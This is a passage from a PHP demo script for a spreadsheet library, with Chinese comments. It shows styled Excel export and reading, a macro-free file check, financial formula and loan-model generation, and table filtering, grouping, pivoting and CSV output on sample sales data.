            6 => 'height', 7 => 'body_weight', 8 => 'vital_capacity', 9 => 'result']],
    ]);
    echo '  自定义列名：row_3='.json_encode($namedData['sheet1']['rows']['row_3'], JSON_UNESCAPED_UNICODE)."\n";

    section('行/列/单元格高级样式与 VBA 宏静态分析');
    $styledPath = $workDir.'/高级样式表.xlsx';
    Export::make()->addSheet('样式', [['标题', '说明'], ['上标', '保护']], [
        'styles' => ['A2' => ['vert_align' => 'superscript', 'font_outline' => true, 'quote_prefix' => true,
            'protection' => ['locked' => false, 'hidden' => true]]],
        'rowStyles' => ['1:1' => ['bold' => true, 'fill' => 'D9E1F2']],
        'columnStyles' => ['B:B' => ['format' => '@', 'align' => 'center']],
    ])->save($styledPath);
    reportFile($styledPath, $generatedFiles);
    $styledRead = Import::read($styledPath, ['include_styles' => true]);
    echo '  往返样式：A2.vert_align='.($styledRead['样式']['cell_styles']['A2']['vert_align'] ?? 'null')
        .'，B2.format='.($styledRead['样式']['cell_styles']['B2']['format'] ?? 'null')."\n";
    echo '  无宏文件检测：'.Macro::inspect($styledPath)['summary']."\n";

    section('财务复杂公式、会计格式与 Finance 模型');
    $engine = new Formula(['CF' => [[-10000, 3000, 4000, 5000]]]);
    echo '  PMT='.round((float) $engine->evaluate('=PMT(0.05,12,100000)'), 2)
        .'；IRR='.round((float) $engine->evaluate('=IRR(CF!A1:D1)'), 6)
        .'；MIRR='.round((float) $engine->evaluate('=MIRR(CF!A1:D1,0.1,0.12)'), 6)
        .'；DOLLARDE(1.02,16)='.$engine->evaluate('=DOLLARDE(1.02,16)')."\n";
    $financePath = $workDir.'/财务模型示例.xlsx';
    Finance::loanSchedule(['principal' => 1000000, 'annual_rate' => 0.048, 'years' => 5])
        ->save($financePath);
    reportFile($financePath, $generatedFiles);
    $financeRead = Import::read($financePath);
    echo '  贷款参数：月供='.round((float) $financeRead['贷款参数']['rows'][7][1], 2)
        .'；累计利息='.round((float) $financeRead['贷款参数']['rows'][8][1], 2)
        .'；末期余额='.round((float) $financeRead['还款计划']['rows'][60][7], 4)."\n";
    foreach (['depreciation', 'cashFlow', 'incomeStatement', 'balanceSheet', 'budget', 'portfolio', 'bondPricing'] as $model) {
        $path = $workDir.'/财务_'.$model.'.xlsx';
        Finance::$model()->save($path);
        reportFile($path, $generatedFiles);
    }
    echo '  已生成 8 类财务模型，全部公式缓存值可直接读取。'."\n";

    section('复杂表格数据处理与智能识别');
    $salesRows = [
        ['订单号', '客户', '地区', '金额', '下单日期', '邮箱'],
        ['O001', '甲公司', '华东', 1200, '2026-01-05', 'a@example.com'],
        ['O002', '乙公司', '华南', 800, '2026-01-08', 'b@example.com'],
        ['O003', '甲公司', '华东', 1500, '2026-02-11', 'a@example.com'],
        ['O004', '丙公司', '华北', 300, '2026-02-15', 'c@example.com'],
    ];
    $analysis = DataTable::analyze($salesRows);
    echo '  表头行='.$analysis['header_row'].'；邮箱列类型='.$analysis['types']['邮箱']['type']
        .'；金额总和='.$analysis['stats']['金额']['sum']."\n";
    $parsed = DataTable::parseTable($salesRows);
    $filtered = DataTable::filter($parsed['data'], [['column' => '金额', 'op' => 'gte', 'value' => 800]]);
    $sorted = DataTable::sort($filtered, ['金额' => 'desc']);
    $grouped = DataTable::groupBy($salesRows, ['客户'], [
        '总金额' => ['column' => '金额', 'func' => 'sum'],
        '订单数' => ['column' => '订单号', 'func' => 'count'],
    ]);
    echo '  筛选后='.count($filtered).' 条；最高金额订单='.$sorted[0]['订单号']
        .'；甲公司总金额='.$grouped[1][1]."\n";
    $pivot = DataTable::pivot($salesRows, '客户', '地区', '金额', 'sum');
    $structured = DataTable::toStructured($salesRows, ['columns' => [1 => 'order_no', 2 => 'customer', 4 => 'amount']]);
    echo '  透视表列数='.count($pivot[0]).'；结构化首行订单号='.$structured['sheet1']['rows']['row_2']['order_no']."\n";
    $csvText = DataTable::toCsv($salesRows, ['bom' => true]);
    echo '  CSV 字节数='.strlen($csvText).'；分隔符='.DataTable::detectDelimiter($csvText)."\n";

    echo "\n全部示例执行完毕。\n";

} finally {
    // 不再删除生成的文件：保留在磁盘上供用户直接打开验证。
    section('验证结果：本次生成的文件均保留在磁盘上');
    $realWorkDir = realpath($workDir) ?: $workDir;
    echo '示例输出目录：'.$realWorkDir."\n";
    echo '共生成 '.count($generatedFiles)." 个文件：\n";
    foreach ($generatedFiles as $file) {
        echo '  - '.$file.'（'.filesize($file)." 字节）\n";
    }
    echo "\n提示：以上文件可直接用 WPS / Microsoft Excel 打开验证；已注册 FileCleaner 自动清理（7 天 / 200 个 / 200MB）。\n";
}
